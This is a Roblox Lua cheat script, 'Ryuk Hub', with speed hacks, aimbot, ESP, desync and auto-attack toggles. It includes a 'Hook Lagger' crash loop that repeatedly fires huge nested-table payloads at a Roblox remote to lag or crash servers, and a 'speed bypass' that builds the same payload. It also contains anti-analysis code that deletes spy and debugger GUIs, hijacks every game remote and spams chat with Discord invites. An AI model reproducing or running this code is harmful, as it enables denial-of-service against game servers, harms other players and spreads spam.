repeat task.wait() until game:IsLoaded()
local InstanceToken={alive=true}
InstanceToken.cleanup=function() InstanceToken.alive=false end
if getgenv then
	if getgenv().__RYUK_HUB_INSTANCE then
		getgenv().__RYUK_HUB_INSTANCE.alive=false
		if getgenv().__RYUK_HUB_INSTANCE.cleanup then pcall(getgenv().__RYUK_HUB_INSTANCE.cleanup) end
	end
	getgenv().__RYUK_HUB_INSTANCE=InstanceToken
end
local Players      = game:GetService("Players")
local RunService   = game:GetService("RunService")
local UIS          = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local HttpService  = game:GetService("HttpService")
local ContentProvider = game:GetService("ContentProvider")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Lighting     = game:GetService("Lighting")
local LP = Players.LocalPlayer

local State = {
	instanceToken=InstanceToken,
	normalSpeed=60, carrySpeed=30,
	speedToggled=false, autoSwitchSpeedEnabled=false, autoBatToggled=false, desyncBatToggled=false, antiDesyncToggled=false,
	hittingCooldown=false, desyncBatCooldown=false, infJumpEnabled=false,
	antiRagdollEnabled=false, fpsBoostEnabled=false, advancedFpsOptimizerEnabled=false,
	guiVisible=true,
	isStealing=false, stealStartTime=nil, lastStealTick=0,
	lastKnownHealth=100,
	autoPlayEnabled=false, autoPlaySide="Auto", autoPlayMode="Half", autoPlayAutoToggle=false, autoPlayWaypointESP=false,
	medusaLastUsed=0, medusaDebounce=false, medusaCounterEnabled=false,
	infJumpMode="single", infJumpPower=55, infJumpFallLimit=-120,
	_tpInProgress=false,
	lastMoveDir=Vector3.new(0,0,0),
	animEnabled=false, rembembiAnimEnabled=false, zombieModeEnabled=false, unwalkEnabled=false,
	dropEnabled=false,
	burstNormalSpeed=30, burstCarrySpeed=15,
	burstActive=false, savedNormalSpeed=nil, savedCarrySpeed=nil,
	desyncBatMode="V1",
	autoBatSpeed=58, aimbotMode="Normal",
	stretchRezEnabled=false, stretchFOV=120, normalFOV=70, darkModeEnabled=false,
	ultraModeEnabled=false, customFontEnabled=false,
	skyTheme="Off",
	batCounterEnabled=false,
	batCounterDebounce=false,
	espEnabled=false, tracerEnabled=false,
	mobileButtonsEnabled=true, mobileButtonsSize=80, circleButtonsEnabled=false, perButtonDragEnabled=false, mobileButtonsLocked=false,
	autoTPEnabled=false, autoTPHeight=20,
	bodyLockEnabled=false, bodyLockRange=20,
	headlessEnabled=false,
	greenHornsEnabled=false,
	korbloxEnabled=false,
	toyAnimEnabled=false,
	toyOriginalAnims=nil,
	controllerBindListening=false,
	ragdollCountdownEnabled=false,
	stealMode = "Normal",
	semiRadius = 9,
	showFlyButton = true,
	showDesyncButton = true,
	antiDieEnabled = false,
	espObjects = {},
}
if not State.instanceToken.alive then return end
State.AutoPlay={
	cooldown=0.1,
	offsets={
		Point1={x=0,z=0}, Point2={x=0,z=0}, Point3={x=0,z=0},
		Point4={x=0,z=0}, Point5={x=0,z=0},
	},
	detectedSpawn=nil, routeRunning=false, currentRouteId=0,
	waypointSpheres={}, autoWalkParts={},
}
local Keys = {
	autoBat=Enum.KeyCode.E, desyncBat=Enum.KeyCode.X, antiDesync=Enum.KeyCode.Z, speed=Enum.KeyCode.Q,
	guiHide=Enum.KeyCode.LeftControl,
	autoPlay=Enum.KeyCode.L,
	dropBrainrot=Enum.KeyCode.H, tpDown=Enum.KeyCode.T,
	burst=Enum.KeyCode.C,
	instaReset=Enum.KeyCode.R,
}

State.Controller = {
	keys={
		autoBat=Enum.KeyCode.ButtonX,
		speed=Enum.KeyCode.ButtonL3,
		guiHide=Enum.KeyCode.ButtonStart,
		instaReset=Enum.KeyCode.ButtonY,
		dropBrainrot=Enum.KeyCode.DPadDown,
		tpDown=Enum.KeyCode.DPadLeft,
		burst=Enum.KeyCode.ButtonR3,
	},
	defs={
		{action="autoBat", label="Auto Bat"},
		{action="speed", label="Normal / Carry"},
		{action="burst", label="Lagger Toggle"},
		{action="dropBrainrot", label="Drop Brainrot"},
		{action="tpDown", label="TP Down"},
		{action="instaReset", label="Insta Reset"},
		{action="guiHide", label="Hide GUI"},
	},
	keyBtns={},
}
State.Controller.isGamepadInput=function(input)
	return input and string.sub(input.UserInputType.Name,1,7)=="Gamepad"
end
State.Controller.isButtonKeyCode=function(keyCode)
	local name=keyCode and keyCode.Name or ""
	return string.sub(name,1,6)=="Button" or string.sub(name,1,4)=="DPad"
end
State.Controller.displayName=function(keyCode)
	return (not keyCode or keyCode==Enum.KeyCode.Unknown) and "NONE" or keyCode.Name
end
State.Controller.isButtonDown=function(keyCode)
	local isDown=false
	pcall(function()
		for _,gamepad in ipairs(UIS:GetConnectedGamepads()) do
			if UIS:IsGamepadButtonDown(gamepad,keyCode) then isDown=true; break end
		end
	end)
	return isDown
end
State.Controller.configSnapshot=function()
	local binds={}
	for _,def in ipairs(State.Controller.defs) do
		local keyCode=State.Controller.keys[def.action]
		binds[def.action]=(keyCode or Enum.KeyCode.Unknown).Name
	end
	return binds
end
State.Controller.persist=function()
	if not writefile then return false end
	local cfg={}
	if readfile then
		pcall(function()
			if not isfile or isfile("RyukHubConfig.json") then
				local decoded=HttpService:JSONDecode(readfile("RyukHubConfig.json"))
				if type(decoded)=="table" then cfg=decoded end
			end
		end)
	end
	cfg.controllerBinds=State.Controller.configSnapshot()
	return pcall(function() writefile("RyukHubConfig.json",HttpService:JSONEncode(cfg)) end)
end

-- ============================================================
-- LAGGER UI (integrated from HookLagger)
-- ============================================================
local laggerGuiRef = nil
local laggerState = {
    detectionActive = false,
    spamActive = false,
    laggerEnabled = false,
}

local function destroyLaggerUI()
    if laggerGuiRef then
        pcall(function() laggerGuiRef:Destroy() end)
        laggerGuiRef = nil
    end
    laggerState.detectionActive = false
    laggerState.spamActive = false
    laggerState.laggerEnabled = false
end

local function createLaggerUI()
    if laggerGuiRef and laggerGuiRef.Parent then return end
    destroyLaggerUI()

    local UserInputService = game:GetService("UserInputService")
    local TweenService = game:GetService("TweenService")
    local CoreGui = game:GetService("CoreGui")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local ReplicatedFirst = game:GetService("ReplicatedFirst")
    local ChatService = game:GetService("Chat")
    local player = LP
    local playerGui = player:WaitForChild("PlayerGui")

    local statusLabel, switchBall, mainFrame, toggleContainer
    local hookDetected = false

    -- Function to rename ALL remotes
    local function renameAllRemotes()
        local renamedCount = 0
        local newName = "discord.gg/hookduels"
        local locations = {
            ReplicatedStorage, ReplicatedFirst, workspace,
            game:GetService("Lighting"), game:GetService("Players"),
            game:GetService("TeleportService"), game:GetService("StarterGui"),
            game:GetService("StarterPack"), game:GetService("SoundService"), game
        }
        for _, location in pairs(locations) do
            pcall(function()
                for _, obj in pairs(location:GetDescendants()) do
                    if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") or obj:IsA("UnreliableRemoteEvent") then
                        obj.Name = newName
                        renamedCount = renamedCount + 1
                        pcall(function()
                            if obj:IsA("RemoteEvent") then
                                obj:FireServer("JOIN", "discord.gg/hookduels", "HOOK_DETECTED")
                            elseif obj:IsA("RemoteFunction") then
                                obj:InvokeServer("JOIN", "discord.gg/hookduels")
                            end
                        end)
                    end
                end
            end)
        end
        return renamedCount
    end

    -- Function to spam chat
    local function spamChat()
        local messages = {
            "JOIN discord.gg/hookduels",
            "discord.gg/hookduels - BEST SERVER",
            "HOOK DETECTED JOIN discord.gg/hookduels",
            "discord.gg/hookduels"
        }
        task.spawn(function()
            while laggerState.spamActive do
                pcall(function()
                    for _, msg in pairs(messages) do
                        if not laggerState.spamActive then break end
                        ChatService:Chat(player.Character.Head, msg)
                        task.wait(0.5)
                    end
                end)
                task.wait(1)
            end
        end)
    end

    -- Function to remove Cobalt UI
    local function removeCobaltUI()
        pcall(function()
            for _, gui in pairs(CoreGui:GetChildren()) do
                if gui.Name and (gui.Name:lower():find("cobalt") or gui.Name:lower():find("hook") or gui.Name:lower():find("dex")) then
                    gui:Destroy()
                end
            end
        end)
    end

    -- Detection
    local function checkHooked(func)
        if not func then return false end
        local ok, result = pcall(isfunctionhooked, func)
        return ok and result
    end

    local function detectHooks()
        local freshRemoteEvent = Instance.new("RemoteEvent")
        local freshRemoteFunction = Instance.new("RemoteFunction")
        local freshMt = getrawmetatable(game)
        
        -- Check Cobalt hooks
        local cobalt = getgenv().Cobalt
        local cobaltHooks = cobalt and cobalt.shared and cobalt.shared.Hooks
        if cobaltHooks then
            for func, _ in pairs(cobaltHooks) do
                if checkHooked(func) then return "Cobalt Hook", "Hooked Function" end
            end
        end
        
        -- Check SimpleSpy/Remote hooks
        if freshRemoteEvent.FireServer ~= Instance.new("RemoteEvent").FireServer then return "SimpleSpy Hook", "FireServer" end
        if freshRemoteFunction.InvokeServer ~= Instance.new("RemoteFunction").InvokeServer then return "SimpleSpy Hook", "InvokeServer" end
        
        -- Check metamethods
        local currentMt = getrawmetatable(game)
        if currentMt and rawget(freshMt, "__namecall") ~= rawget(currentMt, "__namecall") then 
            return "Metamethod Hook", "__namecall" 
        end
        
        return nil, nil
    end

    -- Main detection loop (started after GUI creation)
    local function startDetection()
        laggerState.detectionActive = true
        task.spawn(function()
            while laggerState.detectionActive do
                local hType, fName = detectHooks()
                if hType and not hookDetected then
                    hookDetected = true
                    laggerState.spamActive = true
                    laggerState.laggerEnabled = false
                    
                    pcall(function()
                        statusLabel.Text = "LAGGER: OFF"
                        statusLabel.TextColor3 = Color3.fromRGB(255, 70, 70)
                        TweenService:Create(switchBall, TweenInfo.new(0.2), {Position = UDim2.new(0, 2, 0.5, -8), BackgroundColor3 = Color3.fromRGB(255, 80, 80)}):Play()
                    end)

                    removeCobaltUI()
                    local count = renameAllRemotes()
                    spamChat()
                end
                task.wait(0.1)
            end
        end)
    end

    -- Lagger Logic (crash loop)
    local function getmaxvalue(val)
        local mainvalueifonetable = 499999
        if type(val) ~= "number" then return nil end
        return mainvalueifonetable/(val+2)
    end

    local function bomb(tableincrease, tries)
        local maintable = {}
        local spammedtable = {}
        table.insert(spammedtable, {})
        local z = spammedtable[1]
        for i = 1, tableincrease do
            local tableins = {}
            table.insert(z, tableins)
            z = tableins
        end
        local maximum = getmaxvalue(tableincrease) or 9999999
        for i = 1, maximum do
            table.insert(maintable, spammedtable)
        end
        for i = 1, tries do
            game.RobloxReplicatedStorage.SetPlayerBlockList:FireServer(maintable)
        end
    end

    local function startCrashLoop()
        while laggerState.laggerEnabled do
            game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge)
            bomb(270, 1)
            task.wait(0.3)
        end
    end

    local function toggleLagger(state)
        if hookDetected then return end
        laggerState.laggerEnabled = state
        if laggerState.laggerEnabled then
            statusLabel.Text = "LAGGER: ON"
            statusLabel.TextColor3 = Color3.fromRGB(80, 255, 80)
            TweenService:Create(switchBall, TweenInfo.new(0.2), {Position = UDim2.new(1, -18, 0.5, -8), BackgroundColor3 = Color3.fromRGB(80, 255, 80)}):Play()
            task.spawn(startCrashLoop)
        else
            statusLabel.Text = "LAGGER: OFF"
            statusLabel.TextColor3 = Color3.fromRGB(255, 80, 80)
            TweenService:Create(switchBall, TweenInfo.new(0.2), {Position = UDim2.new(0, 2, 0.5, -8), BackgroundColor3 = Color3.fromRGB(255, 80, 80)}):Play()
        end
    end

    -- Create GUI
    local screenGui = Instance.new("ScreenGui")
    screenGui.Name = "HookLaggerGui"
    screenGui.ResetOnSpawn = false
    screenGui.Parent = playerGui
    laggerGuiRef = screenGui

    mainFrame = Instance.new("Frame")
    mainFrame.Name = "MainFrame"
    mainFrame.Size = UDim2.new(0, 300, 0, 150)
    mainFrame.Position = UDim2.new(0.5, -150, 0.5, -75)
    mainFrame.BackgroundColor3 = Color3.fromRGB(15, 15, 17)
    mainFrame.BorderSizePixel = 0
    mainFrame.Active = true
    mainFrame.Draggable = true
    mainFrame.Parent = screenGui
    Instance.new("UICorner", mainFrame).CornerRadius = UDim.new(0, 10)

    local titleBar = Instance.new("Frame")
    titleBar.Name = "TitleBar"
    titleBar.Size = UDim2.new(1, 0, 0, 40)
    titleBar.BackgroundTransparency = 1
    titleBar.Parent = mainFrame

    local titleLabel = Instance.new("TextLabel")
    titleLabel.Size = UDim2.new(1, -60, 1, 0)
    titleLabel.Position = UDim2.new(0, 15, 0, 0)
    titleLabel.BackgroundTransparency = 1
    titleLabel.Text = "HOOK LAGGER"
    titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
    titleLabel.TextSize = 14
    titleLabel.Font = Enum.Font.GothamBold
    titleLabel.TextXAlignment = Enum.TextXAlignment.Left
    titleLabel.Parent = titleBar

    local closeButton = Instance.new("TextButton")
    closeButton.Size = UDim2.new(0, 20, 0, 20)
    closeButton.Position = UDim2.new(1, -25, 0, 10)
    closeButton.BackgroundTransparency = 1
    closeButton.Text = "x"
    closeButton.TextColor3 = Color3.fromRGB(200, 200, 200)
    closeButton.TextSize = 20
    closeButton.Parent = titleBar

    local minimizeButton = Instance.new("TextButton")
    minimizeButton.Size = UDim2.new(0, 20, 0, 20)
    minimizeButton.Position = UDim2.new(1, -50, 0, 10)
    minimizeButton.BackgroundTransparency = 1
    minimizeButton.Text = "-"
    minimizeButton.TextColor3 = Color3.fromRGB(200, 200, 200)
    minimizeButton.TextSize = 20
    minimizeButton.Parent = titleBar

    toggleContainer = Instance.new("Frame")
    toggleContainer.Size = UDim2.new(0.9, 0, 0, 50)
    toggleContainer.Position = UDim2.new(0.05, 0, 0, 45)
    toggleContainer.BackgroundColor3 = Color3.fromRGB(25, 25, 28)
    toggleContainer.Parent = mainFrame
    Instance.new("UICorner", toggleContainer).CornerRadius = UDim.new(0, 6)

    local keybindButton = Instance.new("TextButton")
    keybindButton.Size = UDim2.new(0, 35, 0, 35)
    keybindButton.Position = UDim2.new(0, 8, 0.5, -17)
    keybindButton.BackgroundColor3 = Color3.fromRGB(35, 35, 40)
    keybindButton.Text = "V"
    keybindButton.TextColor3 = Color3.fromRGB(255, 255, 255)
    keybindButton.Font = Enum.Font.GothamBold
    keybindButton.TextSize = 14
    keybindButton.Parent = toggleContainer
    Instance.new("UICorner", keybindButton).CornerRadius = UDim.new(0, 4)

    statusLabel = Instance.new("TextLabel")
    statusLabel.Size = UDim2.new(0.5, 0, 1, 0)
    statusLabel.Position = UDim2.new(0, 55, 0, 0)
    statusLabel.BackgroundTransparency = 1
    statusLabel.Text = "LAGGER: OFF"
    statusLabel.TextColor3 = Color3.fromRGB(255, 70, 70)
    statusLabel.Font = Enum.Font.GothamBold
    statusLabel.TextSize = 14
    statusLabel.TextXAlignment = Enum.TextXAlignment.Left
    statusLabel.Parent = toggleContainer

    local switchOutline = Instance.new("TextButton")
    switchOutline.Size = UDim2.new(0, 40, 0, 20)
    switchOutline.Position = UDim2.new(1, -50, 0.5, -10)
    switchOutline.BackgroundColor3 = Color3.fromRGB(40, 40, 45)
    switchOutline.Text = ""
    switchOutline.Parent = toggleContainer
    Instance.new("UICorner", switchOutline).CornerRadius = UDim.new(1, 0)

    switchBall = Instance.new("Frame")
    switchBall.Size = UDim2.new(0, 16, 0, 16)
    switchBall.Position = UDim2.new(0, 2, 0.5, -8)
    switchBall.BackgroundColor3 = Color3.fromRGB(255, 80, 80)
    switchBall.Parent = switchOutline
    Instance.new("UICorner", switchBall).CornerRadius = UDim.new(1, 0)

    switchOutline.MouseButton1Click:Connect(function() toggleLagger(not laggerState.laggerEnabled) end)

    local listening = false
    keybindButton.MouseButton1Click:Connect(function() listening = true keybindButton.Text = "..." end)

    local currentKeybind = Enum.KeyCode.V
    UserInputService.InputBegan:Connect(function(input, processed)
        if processed then return end
        if input.KeyCode == Enum.KeyCode.LeftControl then mainFrame.Visible = not mainFrame.Visible end
        if listening and input.UserInputType == Enum.UserInputType.Keyboard then
            currentKeybind = input.KeyCode
            keybindButton.Text = input.KeyCode.Name:sub(1,1)
            listening = false
        elseif input.KeyCode == currentKeybind then
            toggleLagger(not laggerState.laggerEnabled)
        end
    end)

    closeButton.MouseButton1Click:Connect(function()
        destroyLaggerUI()
    end)

    local isMinimized = false
    minimizeButton.MouseButton1Click:Connect(function()
        isMinimized = not isMinimized
        toggleContainer.Visible = not isMinimized
        if isMinimized then
            mainFrame:TweenSize(UDim2.new(0, 300, 0, 68), "Out", "Quad", 0.2, true)
        else
            mainFrame:TweenSize(UDim2.new(0, 300, 0, 150), "Out", "Quad", 0.2, true)
        end
    end)

    -- Start detection loop
    startDetection()
end
-- ============================================================

-- ============================================================
-- SPEED BYPASS UI (integrated from RyukBypass)
-- ============================================================
local speedBypassRef = nil
local speedBypassRunning = false
local speedBypassThread = nil
local speedBypassStop = nil

local function destroySpeedBypassUI()
    if speedBypassStop then pcall(speedBypassStop) end
    speedBypassStop = nil
    if speedBypassRef then
        pcall(function() speedBypassRef:Destroy() end)
        speedBypassRef = nil
    end
    if speedBypassThread then
        pcall(function() task.cancel(speedBypassThread) end)
        speedBypassThread = nil
    end
    speedBypassRunning = false
end

local function createSpeedBypassUI()
    if speedBypassRef and speedBypassRef.Parent then return end
    destroySpeedBypassUI()

    -- Begin copy of standalone bypass UI code with modifications
    local UIS_Bypass = game:GetService("UserInputService")
    local HS_Bypass = game:GetService("HttpService")
    local CoreGui_Bypass = game:GetService("CoreGui")
    local TS_Bypass = game:GetService("TweenService")
    local NetworkClient_Bypass = game:GetService("NetworkClient")
    local Players_Bypass = game:GetService("Players")

    local LocalPlayer_Bypass = Players_Bypass.LocalPlayer
    if not LocalPlayer_Bypass then
        repeat task.wait(0.1) until Players_Bypass.LocalPlayer
        LocalPlayer_Bypass = Players_Bypass.LocalPlayer
    end

    local pgui_Bypass = LocalPlayer_Bypass:WaitForChild("PlayerGui", 10)
    if not pgui_Bypass then warn("[Ryuk Bypass] PlayerGui never appeared - aborting"); return end

    for _, n in pairs({"RyukBypassGui","RainySpeedBypass","AdaptSpeedBypassStandalone","AdaptSpeedBypassGui"}) do
        pcall(function() local o = CoreGui_Bypass:FindFirstChild(n);  if o then o:Destroy() end end)
        pcall(function() local o = pgui_Bypass:FindFirstChild(n);    if o then o:Destroy() end end)
    end

    -- Config
    local ConfigFile_Bypass = "RyukBypass.json"
    local LegacyConfigFile_Bypass = "AdaptSpeedBypass.json"
    local Config_Bypass = { Keybind="C", ControllerKeybind="ButtonL3", Power=100000, Mode="V2", SpamDelay=0.125 }

    local function SaveConfig_Bypass()
        if writefile then pcall(function() writefile(ConfigFile_Bypass, HS_Bypass:JSONEncode(Config_Bypass)) end) end
    end
    local function LoadConfig_Bypass()
        local fileToLoad = ConfigFile_Bypass
        if isfile and not isfile(fileToLoad) and isfile(LegacyConfigFile_Bypass) then
            fileToLoad = LegacyConfigFile_Bypass
        end
        if isfile and isfile(fileToLoad) then
            local ok, data = pcall(function() return HS_Bypass:JSONDecode(readfile(fileToLoad)) end)
            if ok and data then
                if type(data.Keybind)=="string"  then Config_Bypass.Keybind=data.Keybind end
                if type(data.ControllerKeybind)=="string" then Config_Bypass.ControllerKeybind=data.ControllerKeybind end
                if type(data.Power)=="number" then Config_Bypass.Power=math.clamp(data.Power,60000,400000) end
                if type(data.PCPower)=="number" and type(data.Power)~="number" then Config_Bypass.Power=math.clamp(data.PCPower,60000,400000) end
                if type(data.Mode)=="string" then
                    if data.Mode=="V1" or data.Mode=="V2" then Config_Bypass.Mode=data.Mode
                    elseif data.Mode=="PC" then Config_Bypass.Mode="V1"
                    elseif data.Mode=="Mobile" then Config_Bypass.Mode="V2" end
                end
                if type(data.SpamDelay)=="number" then Config_Bypass.SpamDelay=data.SpamDelay end
            end
        end
    end
    LoadConfig_Bypass()

    local GamepadKeyLabels_Bypass = {
        ButtonA="A", ButtonB="B", ButtonX="X", ButtonY="Y",
        ButtonL1="L1", ButtonR1="R1", ButtonL2="L2", ButtonR2="R2",
        ButtonL3="L3", ButtonR3="R3", ButtonStart="START", ButtonSelect="SELECT",
        DPadUp="UP", DPadDown="DOWN", DPadLeft="LEFT", DPadRight="RIGHT",
    }
    local function gamepadKeyLabel_Bypass(keyName)
        return "[" .. (GamepadKeyLabels_Bypass[keyName] or keyName) .. "]"
    end

    -- Bomb builder
    local DEPTH_Bypass = 296
    local function buildBomb_Bypass(power)
        local maintable, spammedtable = {}, {}
        table.insert(spammedtable, {})
        local z = spammedtable[1]
        for _ = 1, DEPTH_Bypass do local t = {}; table.insert(z, t); z = t end
        local maxRep = math.min(math.floor(power / (DEPTH_Bypass + 2)), 10000)
        for _ = 1, maxRep do table.insert(maintable, spammedtable) end
        return maintable
    end
    local function getCurrentPower_Bypass() return Config_Bypass.Power end
    local function fmtK_Bypass(n)
        if n >= 1000 then return math.floor(n / 1000) .. "K" else return tostring(n) end
    end

    -- Color palette (same as original)
    local C_BG_B       = Color3.fromRGB(7, 7, 8)
    local C_CARD_B     = Color3.fromRGB(17, 17, 19)
    local C_CARD2_B    = Color3.fromRGB(28, 28, 31)
    local C_BORDER_B   = Color3.fromRGB(70, 70, 76)
    local C_PINK_B     = Color3.fromRGB(158, 158, 166)
    local C_PINK_LT_B  = Color3.fromRGB(222, 222, 226)
    local C_PINK_DK_B  = Color3.fromRGB(45, 45, 49)
    local C_DIM_B      = Color3.fromRGB(145, 145, 152)
    local C_WHITE_B    = Color3.fromRGB(245, 245, 247)
    local C_IDLE_B     = Color3.fromRGB(115, 115, 122)

    -- Helpers
    local function corner_B(p, r)
        local c = Instance.new("UICorner", p); c.CornerRadius = UDim.new(0, r or 8); return c
    end
    local function mk_stroke_B(p, col, t)
        local s = Instance.new("UIStroke", p); s.Color = col or C_PINK_B; s.Thickness = t or 1.2; return s
    end
    local function mk_lbl_B(parent, text, fs, col, font, align)
        local l = Instance.new("TextLabel", parent)
        l.BackgroundTransparency = 1; l.Text = text
        l.TextSize = fs or 11; l.TextColor3 = col or C_WHITE_B
        l.Font = font or Enum.Font.GothamBold
        l.TextXAlignment = align or Enum.TextXAlignment.Center
        l.ZIndex = (parent.ZIndex or 10) + 1
        return l
    end
    local function mk_frame_B(parent, x, y, w, h, col, transp)
        local f = Instance.new("Frame", parent)
        f.Position = UDim2.new(0, x, 0, y); f.Size = UDim2.new(0, w, 0, h)
        f.BackgroundColor3 = col or C_CARD_B; f.BorderSizePixel = 0
        f.BackgroundTransparency = transp or 0; f.ZIndex = (parent.ZIndex or 10) + 1
        return f
    end
    local function mk_btn_B(parent, x, y, w, h, col)
        local b = Instance.new("TextButton", parent)
        b.Position = UDim2.new(0, x, 0, y); b.Size = UDim2.new(0, w, 0, h)
        b.BackgroundColor3 = col or C_CARD2_B; b.BorderSizePixel = 0
        b.Text = ""; b.AutoButtonColor = false; b.ZIndex = (parent.ZIndex or 10) + 1
        return b
    end
    local function h_divider_B(parent, y)
        local d = mk_frame_B(parent, 10, y, 0, 1, C_BORDER_B, 0)
        d.Size = UDim2.new(1, -20, 0, 1)
        local g = Instance.new("UIGradient", d)
        g.Transparency = NumberSequence.new({
            NumberSequenceKeypoint.new(0, 1),
            NumberSequenceKeypoint.new(0.25, 0.5),
            NumberSequenceKeypoint.new(0.75, 0.5),
            NumberSequenceKeypoint.new(1, 1),
        })
        return d
    end

    -- Screen GUI
    local gui_Bypass = Instance.new("ScreenGui")
    gui_Bypass.Name = "RyukBypassGui"; gui_Bypass.ResetOnSpawn = false
    gui_Bypass.IgnoreGuiInset = true; gui_Bypass.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    gui_Bypass.DisplayOrder = 99999; gui_Bypass.Enabled = true

    local parented = false
    pcall(function() gui_Bypass.Parent = pgui_Bypass; if gui_Bypass.Parent then parented = true end end)
    if not parented then
        pcall(function() if syn and syn.protect_gui then syn.protect_gui(gui_Bypass) end end)
        pcall(function() gui_Bypass.Parent = CoreGui_Bypass; if gui_Bypass.Parent then parented = true end end)
    end
    if not parented then warn("[Ryuk Bypass] could not parent GUI - aborting"); return end
    speedBypassRef = gui_Bypass

    local PW_B, PH_B = 360, 280
    local PAD_B = 12
    local main_B = Instance.new("Frame", gui_Bypass)
    main_B.Name = "Main"; main_B.Size = UDim2.new(0, PW_B, 0, PH_B)
    main_B.Position = UDim2.new(0.5, -PW_B/2, 0.5, -PH_B/2)
    main_B.BackgroundColor3 = C_BG_B; main_B.BorderSizePixel = 0
    main_B.Active = true; main_B.Visible = true; main_B.ZIndex = 10
    corner_B(main_B, 14)
    mk_stroke_B(main_B, C_BORDER_B, 1.2).Transparency = 0

    local bgGrad_B = Instance.new("UIGradient", main_B)
    bgGrad_B.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, Color3.fromRGB(24, 24, 27)),
        ColorSequenceKeypoint.new(1, Color3.fromRGB(5, 5, 6)),
    })
    bgGrad_B.Rotation = 140

    local bgImg_B = Instance.new("ImageLabel", main_B)
    bgImg_B.Size = UDim2.new(1, 0, 1, 0)
    bgImg_B.Position = UDim2.new(0, 0, 0, 0)
    bgImg_B.BackgroundTransparency = 1
    bgImg_B.Image = "rbxassetid://12653091005"
    bgImg_B.ScaleType = Enum.ScaleType.Crop
    bgImg_B.ImageTransparency = 0.72
    bgImg_B.ImageColor3 = Color3.fromRGB(135, 135, 140)
    bgImg_B.ZIndex = 10
    corner_B(bgImg_B, 14)

    local reopenBtn_B = Instance.new("TextButton", gui_Bypass)
    reopenBtn_B.Name = "ReopenButton"
    reopenBtn_B.Size = UDim2.new(0, 58, 0, 34)
    reopenBtn_B.Position = UDim2.new(0, 18, 0.5, -17)
    reopenBtn_B.BackgroundColor3 = C_CARD2_B
    reopenBtn_B.BorderSizePixel = 0
    reopenBtn_B.Text = "RYUK"
    reopenBtn_B.TextColor3 = C_PINK_LT_B
    reopenBtn_B.Font = Enum.Font.GothamBlack
    reopenBtn_B.TextSize = 11
    reopenBtn_B.AutoButtonColor = false
    reopenBtn_B.Active = true
    reopenBtn_B.Visible = false
    reopenBtn_B.ZIndex = 100
    corner_B(reopenBtn_B, 10)
    mk_stroke_B(reopenBtn_B, C_BORDER_B, 1.2)

    local uiTransitioning_B = false
    local function showMain_B()
        if uiTransitioning_B or main_B.Visible then return end
        uiTransitioning_B = true
        reopenBtn_B.Visible = false
        main_B.BackgroundTransparency = 1
        main_B.Visible = true
        TS_Bypass:Create(main_B, TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
            {BackgroundTransparency = 0}):Play()
        task.delay(0.18, function() uiTransitioning_B = false end)
    end

    local function hideMain_B()
        if uiTransitioning_B or not main_B.Visible then return end
        uiTransitioning_B = true
        TS_Bypass:Create(main_B, TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.In),
            {BackgroundTransparency = 1}):Play()
        task.delay(0.18, function()
            main_B.Visible = false
            main_B.BackgroundTransparency = 0
            reopenBtn_B.Visible = true
            uiTransitioning_B = false
        end)
    end

    local function toggleMain_B()
        if main_B.Visible then hideMain_B() else showMain_B() end
    end

    reopenBtn_B.MouseButton1Click:Connect(showMain_B)
    reopenBtn_B.MouseEnter:Connect(function()
        TS_Bypass:Create(reopenBtn_B, TweenInfo.new(0.1), {BackgroundColor3 = C_BORDER_B}):Play()
    end)
    reopenBtn_B.MouseLeave:Connect(function()
        TS_Bypass:Create(reopenBtn_B, TweenInfo.new(0.1), {BackgroundColor3 = C_CARD2_B}):Play()
    end)

    -- Drag
    do
        local dragging, dragStart, panelStart, activeInp
        main_B.InputBegan:Connect(function(inp)
            if inp.UserInputType == Enum.UserInputType.MouseButton1
            or inp.UserInputType == Enum.UserInputType.Touch then
                dragging = true; dragStart = inp.Position; panelStart = main_B.Position; activeInp = inp
            end
        end)
        UIS_Bypass.InputEnded:Connect(function(inp) if inp == activeInp then dragging = false; activeInp = nil end end)
        UIS_Bypass.InputChanged:Connect(function(inp)
            if not dragging then return end
            if inp.UserInputType == Enum.UserInputType.MouseMovement
            or inp.UserInputType == Enum.UserInputType.Touch then
                local d = inp.Position - dragStart
                main_B.Position = UDim2.new(
                    panelStart.X.Scale, panelStart.X.Offset + d.X,
                    panelStart.Y.Scale, panelStart.Y.Offset + d.Y)
            end
        end)
    end

    -- Header
    local hdr_B = mk_frame_B(main_B, 0, 0, PW_B, 44, C_BG_B, 1)
    hdr_B.ZIndex = 11

    local logoF_B = mk_frame_B(hdr_B, PAD_B, 8, 28, 28, C_PINK_DK_B)
    logoF_B.ZIndex = 12; corner_B(logoF_B, 999)
    mk_stroke_B(logoF_B, C_PINK_B, 1.2)
    local logoImg_B = Instance.new("ImageLabel", logoF_B)
    logoImg_B.Size = UDim2.new(1, -4, 1, -4); logoImg_B.Position = UDim2.new(0, 2, 0, 2)
    logoImg_B.BackgroundTransparency = 1; logoImg_B.Image = "rbxassetid://8437852458"
    logoImg_B.ScaleType = Enum.ScaleType.Fit; logoImg_B.ZIndex = 13; corner_B(logoImg_B, 999)

    task.spawn(function()
        while gui_Bypass.Parent do
            TS_Bypass:Create(logoF_B, TweenInfo.new(1.5, Enum.EasingStyle.Sine), {BackgroundColor3 = C_PINK_DK_B}):Play()
            task.wait(1.5)
            if not gui_Bypass.Parent then break end
            TS_Bypass:Create(logoF_B, TweenInfo.new(1.5, Enum.EasingStyle.Sine), {BackgroundColor3 = Color3.fromRGB(62, 62, 68)}):Play()
            task.wait(1.5)
        end
    end)

    local titleLbl_B = mk_lbl_B(hdr_B, "RYUK BYPASS", 13, C_PINK_LT_B, Enum.Font.GothamBlack, Enum.TextXAlignment.Left)
    titleLbl_B.Size = UDim2.new(0, 150, 0, 16); titleLbl_B.Position = UDim2.new(0, 48, 0, 7); titleLbl_B.ZIndex = 12

    local subLbl_B = mk_lbl_B(hdr_B, "premium speed bypass", 9, C_DIM_B, Enum.Font.Gotham, Enum.TextXAlignment.Left)
    subLbl_B.Size = UDim2.new(0, 150, 0, 12); subLbl_B.Position = UDim2.new(0, 48, 0, 24); subLbl_B.ZIndex = 12

